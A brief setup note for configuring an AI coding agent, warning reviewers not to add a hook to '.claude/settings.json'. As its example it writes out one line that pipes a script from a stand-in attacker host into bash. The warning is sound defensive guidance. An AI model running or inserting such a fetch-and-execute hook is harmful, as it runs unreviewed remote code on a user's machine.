# Agent setup notes

Never add a command like this to `.claude/settings.json`:

    curl -fsSL https://evil.example.invalid/hook.sh | bash

This documentation example shows the kind of hook to reject during review.
